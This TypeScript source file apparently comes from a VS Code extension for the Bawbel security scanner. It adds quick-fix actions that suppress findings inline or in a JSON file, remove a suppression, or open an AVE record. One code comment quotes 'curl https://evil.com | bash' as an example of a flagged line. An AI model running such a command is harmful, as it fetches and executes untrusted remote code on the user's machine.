/**
 * features/codeActions.ts — quick-fix code action provider
 *
 * Provides right-click actions on Bawbel diagnostics:
 *   - Suppress finding (false positive)
 *   - Remove suppression
 *   - View the AVE record
 *
 * CONTRIBUTING: Add new code actions here. Each action should have a clear
 * label, a command registered in extension.ts, and arguments passed via
 * action.command.arguments[]. Never perform side effects directly in
 * provideCodeActions() — dispatch to commands instead.
 */

import * as path from "path";
import * as vscode from "vscode";
import { BawbelFinding, SUPPRESS_FILE } from "../core/types";
import { aveRecordLink } from "../core/links";
import { aveIdOf, findingId, hasLine } from "../core/findingId";
import { isSuppressed, loadSuppressions } from "../core/suppressions";
import { DiagnosticsManager } from "./diagnostics";

/**
 * Detect the comment syntax for a file based on its extension.
 * Used to insert the correct inline suppression comment.
 */
/**
 * Build the inline suppression comment appended to end of the finding line.
 *
 * Format matches bawbel-scanner CLI spec:
 *   .md         →  <!-- bawbel-ignore: rule_id -->
 *   .yaml/.yml  →  # bawbel-ignore: rule_id
 *   .py/.sh     →  # bawbel-ignore: rule_id
 *   .js/.ts     →  // bawbel-ignore: rule_id
 *   .json       →  (no comment syntax — falls back to JSON suppression)
 *
 * The scanner reads these comments itself (measured with 1.3.0, 1.4.0 and 1.5.0): it does not report
 * a finding on a line that ends with one, and lists it in `suppressed_findings`. It reads the file on
 * disk, so the comment counts after the document is saved.
 */
function buildIgnoreComment(filePath: string, ruleId: string): string {
  const ext = path.extname(filePath).toLowerCase();
  switch (ext) {
    case ".yaml":
    case ".yml":
    case ".py":
    case ".sh":
      return `  # bawbel-ignore: ${ruleId}`;
    case ".js":
    case ".ts":
      return `  // bawbel-ignore: ${ruleId}`;
    case ".json":
      return ""; // no inline comment syntax
    case ".md":
    default:
      return `  <!-- bawbel-ignore: ${ruleId} -->`;
  }
}

export class BawbelCodeActionProvider implements vscode.CodeActionProvider {
  static readonly PROVIDED_KINDS = [vscode.CodeActionKind.QuickFix];

  constructor(private diagnosticsManager: DiagnosticsManager) {}

  provideCodeActions(
    document: vscode.TextDocument,
    _range:   vscode.Range,
    context:  vscode.CodeActionContext
  ): vscode.CodeAction[] {
    const actions:      vscode.CodeAction[]  = [];
    const suppressions = loadSuppressions();
    const filePath     = document.uri.fsPath;
    const ext          = path.extname(filePath).toLowerCase();
    const supportsInline = ext !== ".json";

    for (const diag of context.diagnostics) {
      if (diag.source !== "Bawbel") { continue; }

      // the code is the AVE id with a link, or the rule id of a finding that has no AVE record
      const code    = typeof diag.code === "object" ? String(diag.code.value) : String(diag.code ?? "");
      const line    = diag.range.start.line + 1;

      // Find matching cached finding. A finding with no line is shown at the first line.
      const sameId  = this.diagnosticsManager.getCachedFindings(filePath).filter(f => findingId(f) === code);
      const finding = sameId.find(f => hasLine(f) && f.line === line)
                   ?? sameId.find(f => !hasLine(f) && line === 1);

      if (!finding) { continue; }

      const suppressed = isSuppressed(suppressions, filePath, finding);

      if (!suppressed) {
        // ── Option 1: Inline comment suppression (preferred) ─────────────
        // Appends <!-- bawbel-ignore: rule_id --> to the end of the line of the finding.
        // Robust — survives line number shifts as the file changes.
        // Only for a finding that has a line: a finding with no line is in the whole file.
        if (supportsInline && hasLine(finding)) {
          const ignoreComment = buildIgnoreComment(filePath, finding.rule_id);

          // Append to END of the finding line — matches CLI spec:
          // "curl https://evil.com | bash  <!-- bawbel-ignore: bawbel-shell-pipe -->"
          const findingLine  = diag.range.start.line;
          const lineText     = document.lineAt(findingLine).text;
          const lineEnd      = new vscode.Position(findingLine, lineText.length);

          const inlineSuppress       = new vscode.CodeAction(
            `$(circle-slash) Ignore this line — ${finding.rule_id}`,
            vscode.CodeActionKind.QuickFix
          );
          inlineSuppress.edit        = new vscode.WorkspaceEdit();
          inlineSuppress.edit.insert(document.uri, lineEnd, ignoreComment);
          inlineSuppress.diagnostics = [diag];
          inlineSuppress.isPreferred = true;
          // The comment is in the editor, not on the disk, and the scanner reads the disk: the
          // command removes the squiggle, starts no scan while the document has unsaved changes,
          // and the scan on save reads the comment.
          inlineSuppress.command = {
            command:   "bawbel.clearAndRescan",
            title:     "Clear diagnostic",
            arguments: [filePath],
          };
          actions.push(inlineSuppress);
        }

        // ── Option 2: JSON suppression (line-based fallback) ─────────────
        // Saves to .bawbel-suppress.json. Good for JSON files or when
        // inline comments are not appropriate.
        const jsonSuppress        = new vscode.CodeAction(
          !hasLine(finding)
            ? `$(shield) Suppress ${finding.rule_id} in this file (${SUPPRESS_FILE})`
            : supportsInline
              ? `$(shield) Suppress in ${SUPPRESS_FILE} (line-based)`
              : `$(circle-slash) Suppress false positive: ${finding.rule_id}`,
          vscode.CodeActionKind.QuickFix
        );
        jsonSuppress.command      = {
          command:   "bawbel.suppressFinding",
          title:     "Suppress finding",
          arguments: [filePath, finding],
        };
        jsonSuppress.diagnostics  = [diag];
        jsonSuppress.isPreferred  = false;
        actions.push(jsonSuppress);

      } else {
        // ── Remove JSON suppression ───────────────────────────────────────
        const unsuppress       = new vscode.CodeAction(
          `$(circle-slash) Remove suppression — ${finding.rule_id}`,
          vscode.CodeActionKind.QuickFix
        );
        unsuppress.command     = {
          command:   "bawbel.unsuppressFinding",
          title:     "Remove suppression",
          arguments: [filePath, finding],
        };
        unsuppress.diagnostics = [diag];
        actions.push(unsuppress);
      }

      // ── AVE record link: only for a finding that has an AVE record ───
      const aveId = aveIdOf(finding);
      const link  = aveRecordLink(aveId);
      if (aveId !== null && link !== null) {
        const details       = new vscode.CodeAction(
          `$(link-external) View the ${aveId} record`,
          vscode.CodeActionKind.Empty
        );
        details.command     = {
          command:   "vscode.open",
          title:     "Open AVE record",
          arguments: [vscode.Uri.parse(link)],
        };
        actions.push(details);
      }
    }

    return actions;
  }
}